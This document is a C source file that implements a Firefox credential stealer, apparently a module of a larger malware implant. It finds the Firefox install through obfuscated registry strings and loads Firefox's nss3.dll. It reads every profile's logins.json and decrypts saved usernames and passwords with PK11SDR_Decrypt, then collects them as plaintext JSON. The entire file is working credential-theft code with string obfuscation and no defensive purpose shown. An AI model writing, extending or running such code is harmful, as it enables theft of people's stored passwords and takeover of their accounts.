#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <tlhelp32.h>

/* ── Firefox credential grabber ────────────────────────────────────────
   Dynamically loads nss3.dll from Firefox install directory and uses
   PK11SDR_Decrypt to decrypt saved passwords from logins.json. */

/* NSS types */
typedef enum { SECSuccess = 0, SECFailure = -1, SECWouldBlock = -2 } SECStatus;

typedef struct {
    unsigned int type;
    unsigned char *data;
    unsigned int len;
} SECItem;

/* NSS function pointers */
typedef SECStatus (*NSS_Init_fn)(const char *configdir);
typedef SECStatus (*NSS_Shutdown_fn)(void);
typedef SECStatus (*PK11SDR_Decrypt_fn)(SECItem *data, SECItem *result, void *cx);
typedef void (*SECITEM_FreeItem_fn)(SECItem *item, int freeit);

/* ── Find Firefox install directory via registry ───────────────────── */

static int find_firefox_path(char *path, size_t cap) {
    HKEY hKey;
    /* Try 64-bit registry first */
    char ff_reg[64];
    obf_decrypt_to(OBF_FIREFOX_REG, ff_reg, sizeof(ff_reg));
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, ff_reg, 0,
                      KEY_READ | KEY_WOW64_64KEY, &hKey) == ERROR_SUCCESS) {
        /* Get current version */
        char version[128] = "";
        DWORD vsize = sizeof(version);
        RegQueryValueExA(hKey, "CurrentVersion", NULL, NULL, (BYTE *)version, &vsize);
        RegCloseKey(hKey);

        if (version[0]) {
            char subkey[256];
            char ff_regmain[128];
            obf_decrypt_to(OBF_FIREFOX_REGMAIN, ff_regmain, sizeof(ff_regmain));
            snprintf(subkey, sizeof(subkey), ff_regmain, version);
            obf_wipe(ff_regmain, sizeof(ff_regmain));
            if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0,
                              KEY_READ | KEY_WOW64_64KEY, &hKey) == ERROR_SUCCESS) {
                char install_dir[MAX_PATH] = "";
                DWORD dsize = sizeof(install_dir);
                if (RegQueryValueExA(hKey, "Install Directory", NULL, NULL,
                                     (BYTE *)install_dir, &dsize) == ERROR_SUCCESS) {
                    RegCloseKey(hKey);
                    obf_wipe(ff_reg, sizeof(ff_reg));
                    strncpy(path, install_dir, cap - 1);
                    path[cap - 1] = '\0';
                    return 0;
                }
                RegCloseKey(hKey);
            }
        }
    }
    obf_wipe(ff_reg, sizeof(ff_reg));

    /* Fallback: check common install paths */
    char ff_x64[64], ff_x86[64];
    obf_decrypt_to(OBF_FIREFOX_X64, ff_x64, sizeof(ff_x64));
    obf_decrypt_to(OBF_FIREFOX_X86, ff_x86, sizeof(ff_x86));
    const char *common_paths[] = { ff_x64, ff_x86 };
    for (int i = 0; i < 2; i++) {
        char dll_path[MAX_PATH];
        snprintf(dll_path, sizeof(dll_path), "%s\\nss3.dll", common_paths[i]);
        if (GetFileAttributesA(dll_path) != INVALID_FILE_ATTRIBUTES) {
            strncpy(path, common_paths[i], cap - 1);
            path[cap - 1] = '\0';
            obf_wipe(ff_x64, sizeof(ff_x64));
            obf_wipe(ff_x86, sizeof(ff_x86));
            return 0;
        }
    }
    obf_wipe(ff_x64, sizeof(ff_x64));
    obf_wipe(ff_x86, sizeof(ff_x86));

    return -1;
}

/* ── Find Firefox profile directories from profiles.ini ────────────── */

typedef struct {
    char path[MAX_PATH];
} ff_profile_t;

static int find_firefox_profiles(ff_profile_t *profiles, int max_profiles) {
    int count = 0;
    const char *appdata = getenv("APPDATA");
    if (!appdata) return 0;

    char ini_path[MAX_PATH];
    snprintf(ini_path, sizeof(ini_path), "%s\\Mozilla\\Firefox\\profiles.ini", appdata);

    HANDLE hf = CreateFileA(ini_path, GENERIC_READ, FILE_SHARE_READ,
                            NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;

    DWORD fsize = GetFileSize(hf, NULL);
    if (fsize == 0 || fsize > 1024 * 1024) { CloseHandle(hf); return 0; }

    char *data = (char *)malloc(fsize + 1);
    if (!data) { CloseHandle(hf); return 0; }

    DWORD bytesRead;
    ReadFile(hf, data, fsize, &bytesRead, NULL);
    CloseHandle(hf);
    data[bytesRead] = '\0';

    /* Parse INI: look for Path= and IsRelative= in each [Profile*] section */
    char *line = strtok(data, "\r\n");
    int is_relative = 1;
    char profile_path[MAX_PATH] = "";

    while (line && count < max_profiles) {
        /* Skip whitespace */
        while (*line == ' ' || *line == '\t') line++;

        if (line[0] == '[') {
            /* New section — save previous profile if valid */
            if (profile_path[0] && count < max_profiles) {
                if (is_relative) {
                    snprintf(profiles[count].path, MAX_PATH,
                             "%s\\Mozilla\\Firefox\\%s", appdata, profile_path);
                } else {
                    strncpy(profiles[count].path, profile_path, MAX_PATH - 1);
                }
                /* Verify the profile directory exists */
                if (GetFileAttributesA(profiles[count].path) != INVALID_FILE_ATTRIBUTES)
                    count++;
            }
            profile_path[0] = '\0';
            is_relative = 1;
        } else if (strncmp(line, "Path=", 5) == 0) {
            strncpy(profile_path, line + 5, MAX_PATH - 1);
            /* Normalize slashes */
            for (char *c = profile_path; *c; c++)
                if (*c == '/') *c = '\\';
        } else if (strncmp(line, "IsRelative=", 11) == 0) {
            is_relative = (line[11] == '1');
        }

        line = strtok(NULL, "\r\n");
    }

    /* Save last profile */
    if (profile_path[0] && count < max_profiles) {
        if (is_relative) {
            snprintf(profiles[count].path, MAX_PATH,
                     "%s\\Mozilla\\Firefox\\%s", appdata, profile_path);
        } else {
            strncpy(profiles[count].path, profile_path, MAX_PATH - 1);
        }
        if (GetFileAttributesA(profiles[count].path) != INVALID_FILE_ATTRIBUTES)
            count++;
    }

    free(data);
    return count;
}

/* ── Simple JSON string extractor for logins.json ──────────────────── */

static char *json_extract_string(const char *json, const char *key) {
    char needle[128];
    snprintf(needle, sizeof(needle), "\"%s\":\"", key);
    const char *start = strstr(json, needle);
    if (!start) {
        /* Try with space after colon */
        snprintf(needle, sizeof(needle), "\"%s\": \"", key);
        start = strstr(json, needle);
        if (!start) return NULL;
    }
    start += strlen(needle);
    const char *end = strchr(start, '"');
    if (!end) return NULL;

    size_t vlen = end - start;
    char *val = (char *)malloc(vlen + 1);
    if (!val) return NULL;
    memcpy(val, start, vlen);
    val[vlen] = '\0';
    return val;
}

/* ── Base64 decode for Firefox encrypted data ──────────────────────── */

static const unsigned char ff_b64_table[256] = {
    ['A']=0,['B']=1,['C']=2,['D']=3,['E']=4,['F']=5,['G']=6,['H']=7,
    ['I']=8,['J']=9,['K']=10,['L']=11,['M']=12,['N']=13,['O']=14,['P']=15,
    ['Q']=16,['R']=17,['S']=18,['T']=19,['U']=20,['V']=21,['W']=22,['X']=23,
    ['Y']=24,['Z']=25,
    ['a']=26,['b']=27,['c']=28,['d']=29,['e']=30,['f']=31,['g']=32,['h']=33,
    ['i']=34,['j']=35,['k']=36,['l']=37,['m']=38,['n']=39,['o']=40,['p']=41,
    ['q']=42,['r']=43,['s']=44,['t']=45,['u']=46,['v']=47,['w']=48,['x']=49,
    ['y']=50,['z']=51,
    ['0']=52,['1']=53,['2']=54,['3']=55,['4']=56,['5']=57,['6']=58,['7']=59,
    ['8']=60,['9']=61,['+']=62,['/']=63,
};

static int ff_base64_decode(const char *in, size_t in_len, uint8_t **out, size_t *out_len) {
    size_t max_out = (in_len * 3) / 4 + 4;
    *out = (uint8_t *)malloc(max_out);
    if (!*out) return -1;

    size_t olen = 0;
    uint32_t accum = 0;
    int bits = 0;
    for (size_t i = 0; i < in_len; i++) {
        char c = in[i];
        if (c == '=' || c == '\n' || c == '\r' || c == ' ') continue;
        accum = (accum << 6) | ff_b64_table[(unsigned char)c];
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            (*out)[olen++] = (uint8_t)(accum >> bits);
        }
    }
    *out_len = olen;
    return 0;
}

/* ── Check if a process is running by name ─────────────────────────── */

static int is_process_running(const char *exe_name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe = { 0 };
    pe.dwSize = sizeof(pe);
    BOOL ok = Process32First(snap, &pe);
    while (ok) {
        if (_stricmp(pe.szExeFile, exe_name) == 0) {
            CloseHandle(snap);
            return 1;
        }
        ok = Process32Next(snap, &pe);
    }
    CloseHandle(snap);
    return 0;
}

/* ── NSS_Init with timeout (blocks if profile is locked) ──────────── */

typedef struct {
    NSS_Init_fn fn;
    const char *config;
    SECStatus result;
} nss_init_ctx_t;

static DWORD WINAPI nss_init_thread_fn(LPVOID arg) {
    nss_init_ctx_t *ctx = (nss_init_ctx_t *)arg;
    ctx->result = ctx->fn(ctx->config);
    return 0;
}

static SECStatus nss_init_with_timeout(NSS_Init_fn fn, const char *config, DWORD timeout_ms) {
    nss_init_ctx_t ctx = { fn, config, SECFailure };
    HANDLE hThread = CreateThread(NULL, 0, nss_init_thread_fn, &ctx, 0, NULL);
    if (!hThread) return SECFailure;

    DWORD wait = WaitForSingleObject(hThread, timeout_ms);
    if (wait == WAIT_TIMEOUT) {
        /* NSS_Init is stuck — can't safely TerminateThread (heap corruption risk)
           so just detach and abandon. The thread will eventually finish or die
           when the process exits. Mark as failed. */
        CloseHandle(hThread);
        return SECFailure;
    }
    CloseHandle(hThread);
    return ctx.result;
}

/* ── Main Firefox grabber ──────────────────────────────────────────── */

void creds_grab_firefox(json_buf_t *j, json_buf_t *errors) {
    jb_begin_arr(j, "firefox_passwords");

    /* Skip if Firefox is running — NSS_Init blocks on locked profile DBs */
    if (is_process_running("firefox.exe")) {
        jb_add_error(errors, "firefox", "Firefox is running — skipped to avoid hang");
        jb_end_arr(j);
        return;
    }

    /* Find Firefox install dir for nss3.dll */
    char ff_dir[MAX_PATH];
    if (find_firefox_path(ff_dir, sizeof(ff_dir)) < 0) {
        jb_add_error(errors, "firefox", "Firefox not installed");
        jb_end_arr(j);
        return;
    }

    /* Add Firefox dir to DLL search path and load nss3.dll */
    SetDllDirectoryA(ff_dir);

    char nss_path[MAX_PATH];
    snprintf(nss_path, sizeof(nss_path), "%s\\nss3.dll", ff_dir);

    HMODULE hNSS = LoadLibraryA(nss_path);
    if (!hNSS) {
        jb_add_error(errors, "firefox", "failed to load nss3.dll");
        SetDllDirectoryA(NULL);
        jb_end_arr(j);
        return;
    }

    NSS_Init_fn pNSS_Init = (NSS_Init_fn)GetProcAddress(hNSS, "NSS_Init");
    NSS_Shutdown_fn pNSS_Shutdown = (NSS_Shutdown_fn)GetProcAddress(hNSS, "NSS_Shutdown");
    PK11SDR_Decrypt_fn pPK11SDR_Decrypt = (PK11SDR_Decrypt_fn)GetProcAddress(hNSS, "PK11SDR_Decrypt");
    SECITEM_FreeItem_fn pSECITEM_FreeItem = (SECITEM_FreeItem_fn)GetProcAddress(hNSS, "SECITEM_FreeItem");

    if (!pNSS_Init || !pNSS_Shutdown || !pPK11SDR_Decrypt || !pSECITEM_FreeItem) {
        jb_add_error(errors, "firefox", "failed to resolve NSS functions");
        FreeLibrary(hNSS);
        SetDllDirectoryA(NULL);
        jb_end_arr(j);
        return;
    }

    /* Find Firefox profiles */
    ff_profile_t profiles[16];
    int nprofiles = find_firefox_profiles(profiles, 16);

    if (nprofiles == 0) {
        jb_add_error(errors, "firefox", "no Firefox profiles found");
        FreeLibrary(hNSS);
        SetDllDirectoryA(NULL);
        jb_end_arr(j);
        return;
    }

    for (int p = 0; p < nprofiles; p++) {
        /* Initialize NSS with this profile */
        char nss_config[MAX_PATH + 16];
        snprintf(nss_config, sizeof(nss_config), "sql:%s", profiles[p].path);

        if (nss_init_with_timeout(pNSS_Init, nss_config, 5000) != SECSuccess) {
            /* Try without sql: prefix — 5 second timeout */
            if (nss_init_with_timeout(pNSS_Init, profiles[p].path, 5000) != SECSuccess)
                continue;
        }

        /* Read logins.json */
        char logins_path[MAX_PATH];
        snprintf(logins_path, sizeof(logins_path), "%s\\logins.json", profiles[p].path);

        HANDLE hf = CreateFileA(logins_path, GENERIC_READ, FILE_SHARE_READ,
                                NULL, OPEN_EXISTING, 0, NULL);
        if (hf == INVALID_HANDLE_VALUE) {
            pNSS_Shutdown();
            continue;
        }

        DWORD fsize = GetFileSize(hf, NULL);
        if (fsize == 0 || fsize > 10 * 1024 * 1024) {
            CloseHandle(hf);
            pNSS_Shutdown();
            continue;
        }

        char *data = (char *)malloc(fsize + 1);
        if (!data) { CloseHandle(hf); pNSS_Shutdown(); continue; }

        DWORD bytesRead;
        ReadFile(hf, data, fsize, &bytesRead, NULL);
        CloseHandle(hf);
        data[bytesRead] = '\0';

        /* Parse each login entry — find "encryptedUsername" and "encryptedPassword" */
        const char *cursor = data;
        while ((cursor = strstr(cursor, "\"hostname\"")) != NULL) {
            /* Extract fields */
            char *hostname = json_extract_string(cursor, "hostname");
            char *enc_user = json_extract_string(cursor, "encryptedUsername");
            char *enc_pass = json_extract_string(cursor, "encryptedPassword");

            if (enc_user && enc_pass) {
                /* Base64 decode and decrypt */
                uint8_t *user_data = NULL, *pass_data = NULL;
                size_t user_len = 0, pass_len = 0;

                char username[512] = "", password[512] = "";

                if (ff_base64_decode(enc_user, strlen(enc_user), &user_data, &user_len) == 0 && user_data) {
                    SECItem input = { 0, user_data, (unsigned int)user_len };
                    SECItem output = { 0, NULL, 0 };
                    if (pPK11SDR_Decrypt(&input, &output, NULL) == SECSuccess && output.data) {
                        size_t cplen = output.len;
                        if (cplen >= sizeof(username)) cplen = sizeof(username) - 1;
                        memcpy(username, output.data, cplen);
                        username[cplen] = '\0';
                        pSECITEM_FreeItem(&output, 0);
                    }
                    free(user_data);
                }

                if (ff_base64_decode(enc_pass, strlen(enc_pass), &pass_data, &pass_len) == 0 && pass_data) {
                    SECItem input = { 0, pass_data, (unsigned int)pass_len };
                    SECItem output = { 0, NULL, 0 };
                    if (pPK11SDR_Decrypt(&input, &output, NULL) == SECSuccess && output.data) {
                        size_t cplen = output.len;
                        if (cplen >= sizeof(password)) cplen = sizeof(password) - 1;
                        memcpy(password, output.data, cplen);
                        password[cplen] = '\0';
                        pSECITEM_FreeItem(&output, 0);
                    }
                    free(pass_data);
                }

                jb_begin_obj(j);
                jb_kv(j, "url", hostname ? hostname : "");
                jb_kv(j, "username", username);
                jb_kv(j, "password", password);
                jb_end_obj(j);
            }

            free(hostname);
            free(enc_user);
            free(enc_pass);

            cursor++;
        }

        free(data);
        pNSS_Shutdown();
    }

    FreeLibrary(hNSS);
    SetDllDirectoryA(NULL);
    jb_end_arr(j);
}
